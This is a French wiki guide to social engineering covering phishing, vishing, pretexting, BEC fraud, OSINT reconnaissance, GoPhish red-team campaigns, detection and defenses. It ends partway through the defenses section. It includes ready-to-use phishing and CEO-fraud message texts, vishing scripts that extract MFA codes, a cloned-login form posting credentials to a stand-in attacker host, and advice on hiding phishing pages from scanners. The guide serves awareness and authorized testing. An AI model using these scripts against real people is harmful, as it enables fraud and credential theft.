# Wiki Social Engineering

> Le social engineering est l'art de manipuler des personnes pour qu'elles révèlent des informations confidentielles ou effectuent des actions compromettantes. C'est statistiquement le vecteur d'attaque numéro un. Comprendre ces techniques est indispensable pour les détecter, les prévenir, et les évaluer en audit.

---

## Table des matières

1. [Pourquoi le social engineering fonctionne](#1-pourquoi-le-social-engineering-fonctionne)
2. [Les 6 principes de Cialdini](#2-les-6-principes-de-cialdini)
3. [Phishing : anatomie complète](#3-phishing--anatomie-complète)
4. [Vishing : manipulation par téléphone](#4-vishing--manipulation-par-téléphone)
5. [Smishing et autres vecteurs](#5-smishing-et-autres-vecteurs)
6. [Pretexting : construire une fausse identité](#6-pretexting--construire-une-fausse-identité)
7. [Techniques avancées](#7-techniques-avancées)
8. [OSINT au service du social engineering](#8-osint-au-service-du-social-engineering)
9. [Mener une campagne de phishing (red team)](#9-mener-une-campagne-de-phishing-red-team)
10. [Détection et indicateurs de compromission](#10-détection-et-indicateurs-de-compromission)
11. [Défenses et contre-mesures](#11-défenses-et-contre-mesures)
12. [Frameworks et ressources](#12-frameworks-et-ressources)
13. [Glossaire](#13-glossaire)

---

## 1. Pourquoi le social engineering fonctionne

### L'humain : le maillon le plus faible

On peut patcher un serveur, mettre à jour un antivirus, configurer un pare-feu parfait. Mais on ne peut pas "patcher" un cerveau humain.

Le social engineering exploite des biais cognitifs fondamentaux qui sont câblés dans notre biologie. Ces réflexes existent pour de bonnes raisons (confiance sociale, obéissance à l'autorité, aide mutuelle) mais ils deviennent des vulnérabilités quand un attaquant les exploite délibérément.

```
Statistiques clés :

91% des cyberattaques commencent par un email de phishing
                                           (Deloitte, 2023)

Le temps médian pour qu'un utilisateur clique sur un lien de phishing
est de 21 secondes après réception de l'email.
                                           (Proofpoint, 2023)

Le coût moyen d'une violation de données causée par le phishing
est de 4,91 millions de dollars.
                                           (IBM Cost of Data Breach, 2023)
```

### Le cycle d'une attaque de social engineering

```
1. RECONNAISSANCE     : Collecter des informations sur la cible (OSINT)
         ↓
2. CIBLAGE            : Choisir la cible et le vecteur d'attaque
         ↓
3. PRETEXTE           : Construire un scénario crédible
         ↓
4. CONTACT            : Établir la relation (phishing, appel, visite)
         ↓
5. EXPLOITATION       : Déclencher l'action désirée
         ↓
6. EXTRACTION         : Récupérer l'information ou l'accès
         ↓
7. COUVERTURE         : Effacer les traces, maintenir la confiance
```

### Pourquoi les gens tombent dans le piège

La manipulation fonctionne parce qu'elle crée une **friction cognitive** : notre cerveau doit choisir entre la prudence (lente, réfléchie) et la réaction automatique (rapide, instinctive). Le social engineering pousse vers la réaction automatique.

```
Cerveau lent (système 2) : "Attends, vérifie l'expéditeur, c'est suspect"
Cerveau rapide (système 1) : "Mon patron a besoin de moi MAINTENANT"

Le social engineering active le système 1 et désactive le système 2.
Outils : urgence, autorité, peur, récompense, familiarité.
```

---

## 2. Les 6 principes de Cialdini

Robert Cialdini, psychologue américain, a identifié dans son livre "Influence" (1984) six principes fondamentaux qui régissent la persuasion humaine. Ces principes sont devenus la bible des ingénieurs sociaux.

### 1. Réciprocité

> "Si je te donne quelque chose, tu te sens obligé de me rendre la pareille."

L'être humain est biologiquement câblé pour rembourser les dettes sociales.

```
Exploitation :
  Attaquant envoie un "cadeau" (rapport gratuit, outil utile)
  puis demande en retour un service (accès, informations)

  "J'ai résolu ton problème d'imprimante. Tu pourrais me
   donner ton identifiant pour que je vérifie les logs ?"

Exemples réels :
  → Un pen tester laisse des clés USB "gratuites" dans le parking
  → Un commercial offre un déjeuner avant de demander des accès fournisseur
```

### 2. Engagement et cohérence

> "Une fois qu'une personne s'est engagée dans une direction, elle a du mal à faire marche arrière."

Nous voulons être cohérents avec nos actions passées et nos déclarations.

```
Exploitation (technique du "pied dans la porte") :
  Petite demande d'abord → acceptée → demande plus grande → difficile à refuser

  "Est-ce que vous utilisez bien Office 365 dans votre entreprise ?"
  → "Oui"
  "Ah parfait, j'ai besoin de vérifier votre configuration
   pour l'audit de conformité, vous pouvez me donner accès ?"

Le premier "oui" (non dangereux) crée une tendance à dire "oui" à nouveau.
```

### 3. Preuve sociale

> "Si tout le monde le fait, c'est que c'est normal et acceptable."

En situation d'incertitude, on se base sur le comportement des autres pour décider.

```
Exploitation :
  "Vos collègues ont déjà tous fait la mise à jour de sécurité,
   il ne reste plus que vous."

  "La moitié des employés ont déjà rempli le formulaire
   de vérification d'identité que nous avons envoyé."

Variante : faux avis, faux témoignages, faux logos de clients sur un site de phishing
```

### 4. Autorité

> "On obéit aux figures d'autorité, même sans raison explicite."

L'expérience de Milgram (1961) a montré que 65% des personnes obéissent à une autorité même pour infliger de la douleur à autrui.

```
Exploitation :
  Se faire passer pour :
    → Le PDG ("CEO Fraud" ou "BEC Attack")
    → L'équipe IT / helpdesk
    → Un auditeur externe
    → Les impôts, la police, une banque
    → Un consultant senior

  Signaux d'autorité utilisés :
    → Badges, uniformes (physique)
    → Adresse email avec domaine crédible
    → Jargon technique convaincant
    → Connaissance de noms internes
    → Ton assertif et confiant
```

### 5. Sympathie

> "On aide plus facilement les gens qu'on aime ou qui nous ressemblent."

```
Exploitation :
  Construire une relation de confiance avant d'exploiter
    → Trouver des points communs ("Ah vous êtes aussi de Lyon !")
    → Flatter la cible ("Vos collègues m'ont dit que vous étiez
       la personne la plus compétente pour m'aider")
    → Utiliser un prénom et des détails personnels (OSINT)
    → Ton chaleureux, humour léger

  Technique du "spear phishing" :
    Email personnalisé avec le prénom, l'équipe, un projet en cours
    → La cible pense que seuls ses proches connaissent ces détails
```

### 6. Rareté et urgence

> "Ce qui est rare ou limité dans le temps est perçu comme plus précieux et déclenche l'action immédiate."

```
Exploitation :
  Délais artificiels :
    "Votre compte sera suspendu dans 24 heures si vous ne..."
    "Mise à jour critique : action requise avant ce soir"
    "Offre exclusive valable uniquement aujourd'hui"

  Conséquences immédiates :
    "Votre manager attend cette information pour la réunion de 14h"
    "Le client final est en attente, j'ai besoin de ces accès maintenant"

  Impact : désactive la vérification, pousse à l'action instinctive
```

---

## 3. Phishing : anatomie complète

### Définition et variantes

**Phishing** : envoi massif ou ciblé d'emails frauduleux imitant une entité de confiance pour pousser la victime à cliquer, remplir un formulaire, ou télécharger quelque chose.

| Variante | Ciblage | Description |
|---------|---------|-------------|
| **Phishing classique** | Massif | Envoi à des milliers d'adresses au hasard |
| **Spear Phishing** | Ciblé (personne/groupe) | Personnalisé avec infos OSINT |
| **Whaling** | Dirigeants (PDG, CFO) | Spear phishing sur les très hauts niveaux |
| **Clone Phishing** | Cible existante | Copie d'un email légitime avec lien remplacé |
| **Business Email Compromise (BEC)** | Finance, RH | Usurpation de dirigeant pour virements frauduleux |

### Anatomie d'un email de phishing

```
FROM    : security@appIe.com          ← "l" remplacé par "I" (typosquatting)
TO      : alice.martin@entreprise.fr
SUBJECT : [URGENT] Votre compte Apple ID a été compromis

Corps du message :

  Cher(e) Alice Martin,               ← prénom : légitime ou OSINT
                                          
  Nous avons détecté une connexion suspecte depuis un appareil
  inconnu (iPhone 15, Paris, France) le 28/05/2026 à 03h47.
                                          ← Détails précis = plus crédible
  Pour sécuriser votre compte, veuillez IMMÉDIATEMENT
  vérifier votre identité en cliquant sur le lien ci-dessous :
                                          ← Urgence
  ►► https://apple-security-verify.com/login ◄◄
                                          ← Domaine frauduleux
  Sans action de votre part dans les 24 heures, votre accès
  sera suspendu définitivement.
                                          ← Menace + délai = pression
  L'équipe Sécurité Apple
  
FOOTER  : Mentions légales copiées d'Apple  ← Légitimité apparente
```

### Les techniques d'obfuscation des URLs

Un attaquant ne met jamais son vrai domaine frauduleux en évidence. Il le cache.

**Typosquatting :**
```
apple.com         → appIe.com     (I majuscule à la place de l)
microsoft.com     → microsof.com  (t manquant)
paypal.com        → paypa1.com    (1 chiffre à la place de l)
google.com        → g00gle.com    (deux zéros)
```

**Sous-domaines trompeurs :**
```
apple.com.verify-account.net
        ↑
   "apple.com" est un SOUS-DOMAINE de verify-account.net
   Le vrai domaine est verify-account.net, pas apple.com
```

**URL shorteners :**
```
https://apple.com/verify  →  https://bit.ly/3xK9mP2
                              Impossible de voir la destination réelle
```

**Homoglyphes (caractères Unicode similaires) :**
```
apple.com  →  аpple.com   (le "а" est un caractère cyrillique)
paypal.com →  pаypal.com  (même technique)
→ Impossible à distinguer visuellement sans inspecter l'URL
```

**URL encoding :**
```
https://evil.com/phishing  →  https://evil.com/%70%68%69%73%68%69%6E%67
Les navigateurs décodent automatiquement mais les humains ne voient que l'encodage
```

### La page de phishing : comment elle est construite

La page frauduleuse est une copie quasi-parfaite de la page légitime.

```
Technique de construction :

1. Cloner la page légitime
   wget --mirror --convert-links https://login.microsoft.com

2. Modifier le formulaire pour rediriger vers le serveur attaquant
   <form action="https://evil.com/capture.php">

3. Après soumission : rediriger vers le vrai site
   header("Location: https://login.microsoftonline.com");
   → La victime pense avoir correctement saisi ses identifiants

4. Le serveur attaquant reçoit :
   username=alice.martin@entreprise.fr
   password=MonMotDePasse123!
```

**Phishing "Adversary in the Middle" (AiTM) :**

Technique avancée qui contourne le MFA.

```
Victime → [Proxy attaquant] → Site légitime (Microsoft 365)
                ↑
    L'attaquant relaie tout en temps réel
    Récupère le cookie de session APRÈS authentification MFA
    → Le MFA ne protège plus
    
Outils : Evilginx2, Modlishka, Muraena
```

### Email spoofing : usurper une adresse

Un email peut être envoyé depuis n'importe quelle adresse si le serveur email n'est pas correctement configuré.

```
Vecteur d'exploitation :
  Envoyer un email "depuis" ceo@entreprise.fr sans avoir accès au compte

Défenses qui le bloquent (à vérifier en audit) :
  SPF  : "Seuls ces serveurs peuvent envoyer des emails pour ce domaine"
  DKIM : Signature cryptographique de chaque email
  DMARC: "Que faire si SPF/DKIM échouent ?" (rejeter, quarantine, reporter)

Commande de vérification :
  dig TXT entreprise.fr | grep spf
  dig TXT _dmarc.entreprise.fr
  dig TXT mail._domainkey.entreprise.fr
```

---

## 4. Vishing : manipulation par téléphone

### Principe

**Vishing (Voice Phishing)** : appels téléphoniques frauduleux. La voix humaine crée une connexion émotionnelle et une pression sociale plus forte que l'email.

### Scénarios classiques

**Scénario 1 : L'IT Helpdesk**
```
Attaquant : "Bonjour, je suis Thomas de l'équipe IT.
             Nous détectons une activité suspecte sur votre poste.
             J'ai besoin de vérifier vos accès rapidement.
             Pouvez-vous me confirmer votre identifiant Windows ?"

Victime    : "Bien sûr, c'est alice.martin"

Attaquant  : "Merci. Pour vérifier, vous avez reçu un SMS avec un code ?"

Victime    : "Oui, c'est 847291"

Attaquant  : → Vient de récupérer les identifiants ET contourner le MFA
```

**Scénario 2 : CEO Fraud par téléphone**
```
Attaquant (voix grave, ton urgent) :
  "Alice, c'est François, le PDG. Je suis en réunion confidentielle.
   J'ai besoin que vous fassiez un virement de 45 000€ à ce fournisseur
   avant 17h. Je ne peux pas vous expliquer maintenant, c'est sensible.
   Je vous envoie les coordonnées par email depuis mon compte personnel."

Facteurs de manipulation :
  → Autorité maximum (le PDG)
  → Urgence (avant 17h)
  → Confidentialité (désactive la consultation des collègues)
  → Email "personnel" = adresse frauduleuse facile à créer
```

**Scénario 3 : Fausse banque**
```
Attaquant : "Bonjour, service sécurité BNP Paribas.
             Nous avons bloqué une tentative de virement de 2 400€
             sur votre compte. Pour annuler, j'ai besoin de vérifier
             votre identité."

→ Demande numéro de carte, date d'expiration, CVV, code SMS
```

### Techniques de manipulation vocale

```
Ton assertif et calme    : projette de l'autorité
Utilisation du prénom    : crée de la familiarité
Jargon interne           : "j'ai besoin de votre SAP ID" ou
                            "vérifiez dans l'outil ITSM"
Nom dropping             : "comme me l'a dit votre manager Pierre..."
Silence stratégique      : laisser la victime remplir le vide
Redirection de vérification : "si vous doutez, rappellez notre hotline"
                               (puis donner un faux numéro)
```

### Deepfake vocal : la menace émergente

En 2024, des attaquants ont commencé à utiliser des modèles d'IA pour cloner les voix de dirigeants.

```
Processus :
  1. Collecter des samples vocaux (interviews YouTube, podcasts, réunions Zoom)
  2. Entraîner un modèle TTS (Text-to-Speech) sur la voix cible
  3. Générer un appel téléphonique avec la voix clonée

Cas réel (2024) :
  Un employé de finance a viré 25 millions de dollars lors
  d'un faux appel de groupe Zoom avec des "collègues" générés
  par deepfake (vidéo + voix).
```

---

## 5. Smishing et autres vecteurs

### Smishing (SMS Phishing)

**Smishing** : phishing par SMS. Les SMS ont un taux d'ouverture de 98% contre 20% pour l'email.

```
Exemples de messages types :

[LA POSTE] Votre colis est en attente de livraison.
Frais de douane (1,99€) à régler avant le 30/05/2026 :
→ https://laposte-livraison.com/payer

[IMPOTS] Votre remboursement de 289€ est disponible.
Cliquez ici pour le recevoir sous 48h :
→ http://impots-remboursement.fr/claim

[AMELI] Votre carte Vitale va expirer.
Mettez à jour vos informations :
→ https://ameli-update.com/carte-vitale
```

**Détection :** les vrais organismes n'envoient jamais de lien dans un SMS demandant des informations personnelles ou un paiement.

### Quishing (QR Code Phishing)

**Quishing** : utiliser un QR code malveillant. Les QR codes sont devenus courants post-COVID.

```
Vecteurs :
  → QR code sur une fausse affiche dans un parking "Scanner pour payer"
  → QR code dans un email (contourne les filtres antiphishing qui analysent les URLs)
  → QR code collé par-dessus un vrai QR code dans un restaurant
  → QR code dans un document Word ou PDF joint

Protection : toujours vérifier l'URL avant d'ouvrir après scan
```

### Phishing via réseaux sociaux

```
LinkedIn :
  → Faux recruteur qui envoie un "test technique" contenant un payload
  → Faux profil d'un collègue pour extraire des informations
  → Message : "J'ai vu votre profil, nous cherchons quelqu'un comme vous.
               Voici notre présentation de poste [lien malveillant]"

Instagram/Facebook :
  → Fausse page de marque offrant des codes promo
  → "Vous avez gagné, cliquez pour réclamer"

Teams/Slack :
  → Si accès au tenant Microsoft 365 obtenu par phishing initial
  → Attaquant envoie des liens malveillants en interne
  → Plus crédible car vient d'un "collègue"
```

### Baiting (appâtage physique)

**Baiting** : laisser des objets piégés dans l'espoir que quelqu'un les utilise.

```
USB Dropping :
  → Clé USB laissée dans le parking d'une entreprise
  → Étiquette : "Salaires Q4 2025" ou "Confidentiel RH"
  → 60% des gens branchent une clé USB trouvée
     (étude Université d'Illinois, 2016)

  Contenu : autorun malveillant, Rubber Ducky (émule un clavier),
             exécution automatique d'un payload Metasploit

Chargeurs USB piégés ("Juice Jacking") :
  → Câble USB modifié pour exfiltrer des données
  → Borne de recharge publique compromise
  → O.MG Cable : câble Lightning/USB-C contenant un chip WiFi et un keylogger
```

---

## 6. Pretexting : construire une fausse identité

### Définition

Le **pretexting** est la création d'une histoire inventée (prétexte) pour justifier une demande d'information ou d'accès. C'est le scénario qu'un attaquant construit pour rendre sa manipulation crédible.

### Personas courants utilisés

```
Rôle                    Vecteur d'exploitation
──────────────────────────────────────────────────
Nouvel employé          "Je suis arrivé lundi, j'ai du mal à accéder
                         au VPN, est-ce que vous pouvez m'aider ?"

Prestataire IT          Badge imprimé, polo bleu, boîte à outils
                         "Je viens installer la mise à jour du serveur"

Auditeur externe        "Je réalise un audit pour la direction,
                         j'ai besoin d'accéder à la salle serveurs"

Client VIP              "Je suis le client Renault, j'ai une réunion
                         avec votre directeur commercial dans 5 min"

Fournisseur             "Livraison urgente pour la DSI"

Journaliste             "Je réalise un article sur votre entreprise,
                         pourriez-vous me donner vos contacts RH ?"
```

### Construire un prétexte crédible

Un bon prétexte repose sur **la recherche OSINT préalable**.

```
Sources d'information pour construire le prétexte :

LinkedIn    : organigramme, noms des managers, titres exacts
Site web    : noms des équipes, projets en cours, clients cités
Offres d'emploi : technologies utilisées, noms d'outils internes
Facebook/Instagram : informations personnelles sur les employés
Google Maps : plan des locaux, accès, parkings
WHOIS, DNS  : infrastructure technique

Exemples d'informations récupérables :
  → "Le responsable sécurité s'appelle Marc Dupont"
  → "Ils utilisent SAP et ServiceNow"
  → "Ils ont annoncé un projet de migration Azure en novembre"
  → "La réceptionniste s'appelle Sophie d'après Google Maps reviews"
```

### Impersonation physique (tailgating)

**Tailgating** : suivre quelqu'un dans une zone sécurisée en profitant qu'il tient la porte.

```
Scénario :
  1. L'attaquant attend près d'une porte sécurisée (badge requis)
  2. Un employé entre, l'attaquant passe derrière en disant
     "Merci !" avec un sourire et les mains chargées de cartons
  3. L'employé, pris par la politesse, tient la porte

Contre-mesures :
  → Formation : une personne = un badge, même pour un carton
  → Sas de sécurité (mantrap) : seulement une porte à la fois
  → Receptionniste actif qui challenge toute personne sans badge visible
```

---

## 7. Techniques avancées

### Business Email Compromise (BEC)

**BEC** est l'attaque de social engineering la plus coûteuse. Le FBI estime les pertes à **50 milliards de dollars** entre 2013 et 2023.

```
Processus d'une attaque BEC type :

Phase 1 : Reconnaissance
  → Identifier la cible (comptable, DAF, trésorier)
  → Identifier le PDG ou manager autorisé pour les virements
  → Comprendre les process internes (OSINT sur offres d'emploi, LinkedIn)

Phase 2 : Compromission ou usurpation
  Option A : Compromettre le vrai compte email du PDG
             (phishing classique en amont)
  Option B : Créer un domaine similaire
             ceo@entreprise.com → ceo@entreprlse.com
  Option C : Configurer un email "Display Name" trompeur
             "François Martin CEO <n3mq9@gmail.com>"
             → L'affichage montre "François Martin CEO"
             → Le vrai email passe inaperçu sur mobile

Phase 3 : Exploitation
  Email : "Bonsoir [prénom], j'ai besoin d'un virement urgent
           de 87 000€ vers ce nouveau fournisseur avant demain matin.
           Traitement prioritaire, ne pas en parler avec les équipes,
           c'est une acquisition confidentielle. Merci."

Facteurs de succès :
  → Fin de mois ou de trimestre (période de virements habituels)
  → Vendredi soir (moins de vérification possible)
  → Urgence + confidentialité (désactive le circuit normal)
```

### Watering Hole Attack

Au lieu d'attaquer la cible directement, l'attaquant compromise un site web que la cible visite fréquemment.

```
Analogie : le prédateur attend près du point d'eau
           où sa proie vient boire régulièrement.

Processus :
  1. Identifier les sites fréquentés par la cible
     (forums sectoriels, sites de fournisseurs, portails métier)
  2. Compromettre ce site (injection de code malveillant)
  3. Quand la cible visite le site, son navigateur exécute le payload
  4. Drive-by download ou exploitation de vulnérabilité navigateur

Exemple réel :
  APT32 a compromis le site d'une association professionnelle
  fréquentée par ses cibles dans le secteur de l'automobile.
  Toute visite déclenchait un exploit Firefox.
```

### Supply Chain Social Engineering

Attaquer les fournisseurs d'une cible difficile à atteindre directement.

```
Logique : si je ne peux pas attaquer entreprise_cible.fr,
          j'attaque son fournisseur IT ou son cabinet comptable.
          Une fois le fournisseur compromis, j'utilise sa crédibilité
          pour attaquer la cible finale.

Exemples :
  → Compromettre le compte email d'un avocat partenaire
  → Faux email du prestataire informatique :
    "Mise à jour de notre VPN client à effectuer ce soir"
    [lien vers agent malveillant]
```

### Credential Harvesting

Collecter massivement des identifiants via de faux portails d'authentification.

```
Scénario Microsoft 365 :

Email de phishing avec lien vers :
https://login.microsoft-secure.com/

Page identique à Microsoft :
  → Logo, couleurs, mise en page copiés
  → Champ email + mot de passe
  → Après soumission : redirection vers le vrai Outlook

Stockage serveur attaquant :
  [2026-05-28 14:32:11] alice.martin@cible.fr : MonMdp2024!
  [2026-05-28 14:38:44] jean.dupont@cible.fr  : P@ssword123
  [2026-05-28 15:01:22] marc.leroy@cible.fr   : Summer2025!

Réutilisation :
  → Test sur VPN, Outlook, RDP, Azure, GitHub de l'entreprise
  → Credential stuffing sur les comptes personnels
```

---

## 8. OSINT au service du social engineering

L'OSINT est le moteur de personnalisation des attaques. Plus l'attaquant en sait sur sa cible, plus l'attaque est crédible.

### Reconnaissance sur une entreprise cible

```bash
# Cartographier le domaine email
theHarvester -d entreprise.fr -b all

# Trouver les sous-domaines (VPN, Outlook, etc.)
subfinder -d entreprise.fr
amass enum -d entreprise.fr

# Vérifier SPF/DKIM/DMARC (peut-on spoofer le domaine ?)
dig TXT entreprise.fr | grep spf
dig TXT _dmarc.entreprise.fr

# Trouver les emails exposés dans des fuites
holehe email@entreprise.fr            # Teste sur +100 services
h8mail -t email@entreprise.fr         # Recherche dans les breach DB

# Technologies utilisées (pour personnaliser le prétexte)
whatweb https://entreprise.fr
wappalyzer                            # Extension navigateur
```

### Reconnaissance sur une personne cible

```bash
# Informations LinkedIn (nom, poste, équipe, contacts)
→ Profil public, postes précédents, connexions, recommandations

# Informations personnelles (pour construire confiance/familiarité)
→ Facebook, Instagram (école, ville, famille, hobbies)

# Adresses email possibles (formats courants)
→ prenom.nom@entreprise.fr
→ p.nom@entreprise.fr
→ prenom_nom@entreprise.fr

# Vérifier si l'email est actif
emailhippo, hunter.io, verify-email.org

# Fuites de mots de passe
haveibeenpwned.com          # L'email a-t-il été dans des breaches ?
dehashed.com                # Mots de passe hashés ou en clair leakés
```

### Construire le dossier de reconnaissance

```
Dossier type pour une attaque BEC :

CIBLE FINALE : Marie Dubois, DAF Entreprise ABC
  → Email : m.dubois@abc.fr
  → Téléphone direct : +33 1 XX XX XX XX (trouvé sur site web)
  → Manager : Pierre Martin, PDG

SIGNATAIRE USURPÉ : Pierre Martin, PDG
  → Email réel : p.martin@abc.fr
  → Email spoofé : p.martin@ab-c.fr (trait d'union ajouté)
  → Références personnelles : diplômé HEC, passionné de rugby (LinkedIn)
  → Style d'écriture : formel, utilise "Bien cordialement"

CONTEXTE FAVORABLE :
  → ABC a annoncé une acquisition en cours (article Les Échos)
  → Période : fin de trimestre (beaucoup de virements habituels)
  → Meilleur moment : jeudi 17h ou vendredi matin
```

---

## 9. Mener une campagne de phishing (red team)

### Cadre légal et éthique

```
❌ Toujours dans un cadre légal strict :
  → Contrat signé avec l'organisation cliente
  → Périmètre défini (quels employés, quels vecteurs)
  → Règles d'engagement claires
  → Pas de phishing de systèmes hors périmètre
  → Pas de données récupérées utilisées malicieusement

✅ Objectif : mesurer la résistance des employés,
              identifier les vecteurs d'entrée,
              justifier des budgets de formation.
```

### GoPhish : l'outil standard de phishing

**GoPhish** est un framework open-source pour simuler des campagnes de phishing.

```bash
# Installation
wget https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-linux-64bit.zip
unzip gophish-v0.12.1-linux-64bit.zip
chmod +x gophish
./gophish

# Accès à l'interface admin
https://localhost:3333
Identifiants par défaut : admin / gophish
```

**Architecture GoPhish :**

```
Composants :
  Sending Profiles  : configuration du serveur SMTP (Postfix, SendGrid, AWS SES)
  Landing Pages     : pages de phishing (clonées ou custom)
  Email Templates   : corps des emails avec variables {{.FirstName}}, {{.Email}}
  User Groups       : listes de cibles importées (CSV)
  Campaigns         : associe tout + planifie l'envoi

Variables disponibles dans les templates :
  {{.FirstName}}    : Prénom de la cible
  {{.LastName}}     : Nom
  {{.Email}}        : Email
  {{.Position}}     : Poste
  {{.URL}}          : Lien de tracking unique
  {{.Tracker}}      : Pixel de tracking (détecte l'ouverture)
```

**Métriques trackées automatiquement :**

```
Pour chaque cible :
  Email ouvert        : détecté via pixel 1x1 invisible
  Lien cliqué        : URL unique par cible → tracking précis
  Données soumises   : si la victime remplit le formulaire
  Email signalé      : si la victime reporte comme phishing

Métriques de campagne :
  Taux d'ouverture   : % des emails ouverts
  Taux de clic       : % des cibles ayant cliqué
  Taux de compromis  : % ayant soumis des identifiants
  Taux de report     : % ayant signalé l'email (indicateur de maturité)
```

### Infrastructure d'une campagne réelle

```
Infrastructure minimum :

1. Serveur d'envoi
   → VPS dédié (DigitalOcean, Hetzner)
   → Postfix configuré avec SPF/DKIM/DMARC sur le domaine frauduleux
   → IP "chauffée" (réputation propre, pas sur blacklists)

2. Domaine frauduleux
   → Acheté récemment, ressemble au domaine cible
   → Certificat TLS Let's Encrypt (cadenas vert = confiance)
   → SPF, DKIM configurés pour que les emails passent les filtres

3. Page de phishing
   → Clonée avec HTTrack ou wget
   → Modifiée pour capturer les credentials
   → Hébergée sur le VPS

4. Redirections
   → Après soumission : rediriger vers le vrai site
   → Pages 404 si accédées depuis des IPs suspectes (scanners)

5. GoPhish pour orchestrer
   → Lancer la campagne
   → Collecter les métriques en temps réel
```

### Analyse des résultats d'une campagne

```
Métriques typiques (benchmarks industrie) :

Taux de clic moyen sans formation   : 30-40%
Taux de clic après une formation    : 10-15%
Taux de clic après formations régulières : 5%

Segmentation intéressante :
  → Quels départements cliquent le plus ? (Finance, RH souvent vulnérables)
  → Quelle heure les clics surviennent-ils ? (matin, après déjeuner)
  → Quelle technique fonctionne le mieux ? (urgence, autorité, livraison)

Rapport à produire pour le client :
  → Taux de compromis globaux et par département
  → Profil des victimes (ancienneté, poste)
  → Recommandations : formation ciblée, contrôles techniques
```

---

## 10. Détection et indicateurs de compromission

### Indicateurs dans un email suspect

```
Vérifications immédiates :

[ ] L'adresse email de l'expéditeur correspond-elle au domaine officiel ?
    → Regarder le vrai domaine, pas le display name
    
[ ] Survoler le lien (sans cliquer) : l'URL correspond-elle au texte ?

[ ] L'email demande-t-il des identifiants, mots de passe, codes MFA ?
    → Les services légitimes ne demandent JAMAIS ça par email
    
[ ] Y a-t-il une urgence artificielle ? ("dans les 24h", "immédiatement")

[ ] Fautes d'orthographe, style inhabituel, formulation bizarre ?

[ ] L'email arrive-t-il à une heure inhabituelle (23h, week-end) ?

[ ] Le domaine de l'expéditeur est-il récent ?
    whois domaine-expediteur.com | grep "Creation Date"
    
[ ] Le domaine passe-t-il DMARC ?
    En-têtes email : Authentication-Results: dmarc=fail
```

### Analyser les en-têtes email

```
Afficher les en-têtes complets :
  Gmail   : 3 points → "Afficher l'original"
  Outlook : Fichier → Propriétés

En-têtes importants :

From: "Apple Support" <security@appIe.com>
  → Regarder l'adresse réelle entre < >

Return-Path: bounce@mail-service-27.ru
  → Adresse de réponse différente = suspect

Received: from mail-server.ru (mail-server.ru [185.220.101.42])
  → Serveur d'envoi réel (souvent révélateur)

Authentication-Results: spf=fail; dkim=fail; dmarc=fail
  → L'email a échoué les vérifications d'authenticité

X-Mailer: PHPMailer 6.5.0
  → Indique un script d'envoi automatisé

Message-ID: <abc123@random-server.ru>
  → Domaine dans le Message-ID révèle le vrai serveur
```

### Outils d'analyse d'emails suspects

```bash
# Analyser les en-têtes email
→ https://mxtoolbox.com/EmailHeaders.aspx
→ https://toolbox.googleapps.com/apps/messageheader/

# Vérifier la réputation d'une URL
→ https://urlscan.io/
→ https://www.virustotal.com/gui/home/url
→ https://phishtank.org/

# Vérifier la réputation d'une IP
→ https://www.abuseipdb.com/
→ https://shodan.io/

# Détecter le typosquatting
→ dnstwist -r entreprise.fr      # Génère toutes les variantes typo
→ URLCrazy entreprise.fr

# Analyser un fichier joint suspect (sandboxing)
→ https://app.any.run/
→ https://www.hybrid-analysis.com/
→ https://tria.ge/
```

### Détection technique (côté défenseur)

```
Email Gateway (anti-spam/anti-phishing) :
  → ProofPoint, Mimecast, Microsoft Defender for Office 365
  → Analyse les URLs en temps réel (sandbox)
  → Vérification SPF/DKIM/DMARC automatique
  → Détection des nouveaux domaines similaires (domaine monitoring)

SIEM (corrélation d'événements) :
  → Détection de connexions depuis de nouvelles géolocalisations
  → Alertes sur téléchargements de masse après clic de phishing
  → Détection de l'exfiltration de données (volume inhabituel)

EDR (Endpoint Detection and Response) :
  → Détection de l'exécution de macros suspectes (Word, Excel)
  → Détection de PowerShell obfusqué
  → Détection de processus injectés (parent/child inhabituel)

Indicateurs comportementaux dans les logs :
  → Login depuis une nouvelle IP/pays juste après réception d'un email
  → Téléchargement de fichiers de configuration (Outlook, OneDrive)
  → Création de règles de redirection email vers externe
  → Accès massif aux partages réseau (mouvement latéral post-compromis)
```

---

## 11. Défenses et contre-mesures

### Défenses techniques

```
Couche email :
  ✅ SPF, DKIM, DMARC configurés et en mode "reject"
  ✅ Anti-spam/anti-phishing avec analyse URL en sandbox
  ✅ Blocage des pièces jointes risquées (.exe, .js, .vbs, .hta)
  ✅ Désactivation des macros Office par GPO
  ✅ Bannières sur les emails externes ("⚠️ Email externe")
  ✅ ATP Safe Links (réécriture des URLs, vérification au clic)

Couche authentification :
  ✅ MFA sur TOUS les accès (VPN, email, apps métier)
  ✅ MFA résistant au phishing : FIDO2/WebAuthn (clés de sécurité hardware)
     → Contrairement au SMS/TOTP, impossible à relayer en AiTM
  ✅ Conditional Access : bloquer les connexions depuis des pays non attendus
  ✅ Privileged Access Workstations (PAW) pour les admins

Couche réseau :
  ✅ Filtrage DNS (Cisco Umbrella, Pi-hole, NextDNS)
     → Bloque les domaines malveillants avant même la connexion
  ✅ Proxy web avec inspection TLS
  ✅ Blocage des URL shorteners (bit.ly, tinyurl, etc.) si non nécessaires

Couche endpoint :
  ✅ EDR (CrowdStrike, SentinelOne, Microsoft Defender)
  ✅ Désactivation AutoRun USB
  ✅ Application Whitelisting (seuls les exécutables approuvés tournent)
```

### Défenses humaines (la plus importante)

```
Formation et sensibilisation :

Fréquence : au moins trimestrielle (pas une seule fois par an)

Contenu efficace :
  → Simulations de phishing régulières (GoPhish, KnowBe4, Proofpoint)
  → Formation immédiate pour ceux qui cliquent
  → Exemples réels récents (pas des exemples de 2015)
  → Formation adaptée par département (Finance vs Dev vs RH)

Métriques à suivre :
  → Taux de clic sur simulations (objectif < 5%)
  → Taux de report des emails suspects
  → Temps moyen de report

Procédures claires :
  → Comment signaler un email suspect (bouton "Phish Alert Button")
  → Procedure de virement : toujours vérification vocale
    pour tout virement > X€ via téléphone de confiance (pas celui donné dans l'email)
  → Que faire si on a cliqué ? (signaler immédiatement, pas de punition)
```

### Le protocole de vérification

```
Règle d'or face à toute demande inhabituelle :

1. STOP : ne pas agir dans l'urgence
2. VÉRIFIER : rappeler via un numéro officiel (pas celui fourni dans le message)
3. CONFIRMER : demander une confirmation par un second canal
4. ESCALADER : si doute, escalader au responsable sécurité

Exemple appliqué à une demande de virement BEC :

Email reçu : "PDG demande virement urgent"
1. Stop : ne pas virer immédiatement
2. Appeler le PDG sur son numéro habituel (pas celui de l'email)
3. Confirmer : c'est bien lui qui demande ?
